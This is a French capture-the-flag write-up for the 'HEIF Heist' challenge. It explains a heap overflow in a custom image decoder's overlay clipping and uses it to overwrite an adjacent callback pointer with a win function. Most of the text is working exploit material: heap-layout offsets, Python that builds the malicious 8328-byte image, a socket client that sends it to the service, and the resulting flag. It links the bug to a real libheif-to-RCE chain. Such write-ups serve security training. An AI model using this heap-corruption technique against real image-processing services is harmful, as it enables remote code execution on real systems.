# Write-up — HEIF Heist

> Solution complète. À ne lire qu'après avoir essayé.

## 0. TL;DR

```sh
make -C src
python3 solve/exploit.py --local --verbose
# [*] win_postprocess = 0x....        (affichée par ./src/heifd --version)
# [+] GCDxGLORY{h34p_0v3rfl0w_1n_h31f_10v1_0v3rly}
```

Le fichier malveillant fait 8328 octets : un overlay 160×8 à `dx = -11` avec
plan alpha écrit 33 octets après le canvas et remplace `ctx->postprocess` par
`win_postprocess`.

## 1. Reconnaissance

```sh
$ file src/heifd
ELF 64-bit LSB executable, x86-64, ... not stripped
$ ./src/heifd --version
heifd (heif-heist challenge) 1.0
win_postprocess = 0x....
$ nm -n src/heifd | grep -E 'win_postprocess|noop_postprocess'
.... T noop_postprocess
.... T win_postprocess
```

Non-PIE : l'adresse de la cible est stable et directement affichée, pas
besoin de fuite. Un fichier bénin valide le pipeline :

```sh
$ python3 src/mhifgen.py sample s.mhif
$ ./src/heifd --file s.mhif s.pam && head -c 40 s.pam
P7
WIDTH 24
...
```

Le service parle un protocole binaire : `u32 longueur | MHIF`, puis
`u32 statut | u32 longueur | PAM`.

## 2. Le bug (src/overlay.c)

Normalisation de l'origine avant le clip de largeur :

```c
if (dx < 0) { in_x0 = -dx; out_x0 = 0; in_w -= in_x0; }
if ((uint32_t)dx + in_w > out_w)     /* -11 + 149 == 138 > 128 */
  in_w = out_w - (uint32_t)dx;       /* 128 - (-11) == 139      */
```

Pour `dx = -11`, `Wov = 160`, `out_w = 128` :

| Étape | `in_w` |
| --- | --- |
| initial | 160 |
| `in_w -= in_x0` | 149 |
| clip fautif | **139** (= `out_w + \|dx\|`) |

La boucle alpha écrit `out_x0 + x` pour `x ∈ [11, 139)` → colonnes 11…138,
alors que le canvas n'a que 0…127 : **11 colonnes × 3 = 33 octets** de
débordement sur la dernière ligne. Le chemin opaque (`blend = 0`) copie
`(139-11)*3 = 384` o via un `memcpy` borné (une ligne) : sain. Il faut donc
`blend = 1` + plan alpha.

## 3. La victime (src/decoder.c)

```c
base.data    = malloc(3072);   /* canvas      */
ctx          = malloc(48);     /* overlay_ctx */
overlay.data = malloc(3840);
alpha        = malloc(1280);
```

glibc : `chunk(3072) = 3088 o` → `ctx` à `base + 3088` ; `chunk(48) = 64 o`
→ `size = 0x41`.

```c
typedef struct {
  uint32_t magic;                         /* +0  */
  uint32_t flags;                         /* +4  */
  void (*postprocess)(uint8_t *, size_t); /* +8  */
  char     label[32];                     /* +16 */
} overlay_ctx;
```

Par rapport à `base` : `3072 prev_size`, `3080 size(0x41)`, `3088 magic`,
`3092 flags`, `3096 postprocess`, `3104 label[0]`. Les 33 octets couvrent
`3072…3104` : exactement ce qu'il faut. Le décodeur appelle ensuite :

```c
if (vctx->magic == OVERLAY_CTX_MAGIC) {
  void (*fn)(uint8_t*, size_t) = vctx->postprocess;
  if (fn) fn(data, len);
}
```

## 4. Les 33 octets

| `i` | Champ | Octets |
| --- | --- | --- |
| 0..7 | `prev_size` | `00`×8 |
| 8..15 | `size` | `0x41` LE |
| 16..19 | `magic` | `OVLY` |
| 20..23 | `flags` | `00`×4 |
| 24..31 | `postprocess` | `win_postprocess` LE |
| 32 | `label[0]` | `00` |

Ils proviennent des pixels 139..149 de la dernière ligne de l'overlay
(canal `i % 3`), avec `alpha = 255` pour une copie exacte.

## 5. Construire le fichier à la main (sans mhifgen)

```python
import struct
CANVAS_W, CANVAS_H, CH = 128, 8, 3
OV_W, OV_H = 160, 8
DX = -11
WIN = 0x4053a0            # <- ./src/heifd --version

payload = bytearray(33)
payload[8:16]  = struct.pack("<Q", 0x41)     # chunk size de ctx
payload[16:20] = b"OVLY"                     # magic conserve
payload[24:32] = struct.pack("<Q", WIN)      # postprocess

overlay = bytearray(OV_W * OV_H * CH)
for i, value in enumerate(payload):
    pixel, channel = 139 + i // 3, i % 3
    overlay[(7 * OV_W + pixel) * CH + channel] = value

canvas = bytes(CANVAS_W * CANVAS_H * CH)
alpha  = bytes([255]) * (OV_W * OV_H)

HDR = struct.Struct("<4sHHII")
REC = struct.Struct("<HBBHHIIIIHHhhB7s")
base_off = HDR.size + 3 * REC.size
ov_off   = base_off + len(canvas)
al_off   = ov_off + len(overlay)
rec_iovl = REC.pack(1, 2, 0, CANVAS_W, CANVAS_H, 0, 0, 0, 0, 2, 3, DX, 0, 1, b"\0"*7)
rec_base = REC.pack(2, 1, CH, CANVAS_W, CANVAS_H, base_off, len(canvas), 0, 0, 0, 0, 0, 0, 0, b"\0"*7)
rec_ov   = REC.pack(3, 1, CH, OV_W, OV_H, ov_off, len(overlay), al_off, len(alpha), 0, 0, 0, 0, 0, b"\0"*7)
data = (HDR.pack(b"MHIF", 1, 0, 3, 0) + rec_iovl + rec_base + rec_ov
        + canvas + bytes(overlay) + alpha)
assert len(data) == 8328
open("poc.mhif", "wb").write(data)
```

`src/mhifgen.py poc --win 0x4053a0 poc.mhif` fait la même chose.

## 6. Envoyer la requête

```python
import socket, struct
s = socket.create_connection(("127.0.0.1", 1337))
s.sendall(struct.pack("<I", len(data)) + data)
status, length = struct.unpack("<II", s.recv(8))
pam = b""
while len(pam) < length:
    pam += s.recv(length - len(pam))
print(pam[pam.find(b"GCDxGLORY{"):pam.find(b"GCDxGLORY{") + 60])
```

ou simplement `python3 solve/exploit.py --local` (ou `--remote HOST:PORT`).
L'exploit résout `win_postprocess` via `nm` sur le binaire et construit le
fichier avec `src/mhifgen.py` — rien n'est codé en dur.

## 7. Déroulé côté serveur

1. `mhif_parse()` valide le fichier ;
2. `malloc(3072)` → canvas, `malloc(48)` → `ctx` juste après ;
3. `overlay_images()` : `in_w = 139`, la dernière ligne écrit jusqu'à
   `base+3104` ;
4. `ctx` contient désormais `magic = "OVLY"`, `postprocess = win` ;
5. `ctx_run()` appelle `win_postprocess(canvas, 3072)` ;
6. `win_postprocess` lit le flag (`FLAG_PATH`) et le copie dans le canvas ;
7. le serveur renvoie le PAM, flag inclus.

## 8. Vérifications rapides

```sh
./src/heifd --selftest     # verifie le layout de tas glibc attendu
python3 solve/exploit.py --local --verbose
```

## 9. Pourquoi le correctif upstream résiste

La version corrigée calcule le recouvrement en `int64_t` **avant** de
normaliser :

```
in_w = min(Wov, out_w - dx) = min(160, 139) = 139
in_x0 = 11  ->  in_w = 128
boucle x in [11, 128)  ->  colonnes 11 … 127
```

La dernière écriture tombe sur `base+3071` (dernier octet du canvas) ; `ctx`
n'est jamais atteint, le flag n'apparaît pas. C'est le sens du commit
`85e21ad44eba931314337300a2376b8d28f085ae` (2025-05-05, sans CVE), patché
par Debian via `DSA-6417-1` (2026-08-08).

## 10. Le bug réel

La chaîne complète (vidéo LiveOverflow + article Hacktron) : upload d'image
sur Discourse → ImageMagick → `libheif` → heap overflow → RCE → SSO OpenAI.
Le challenge s'arrête au détournement de callback ; la suite (fuite, write
arbitraire, ROP) est laissée en exercice.
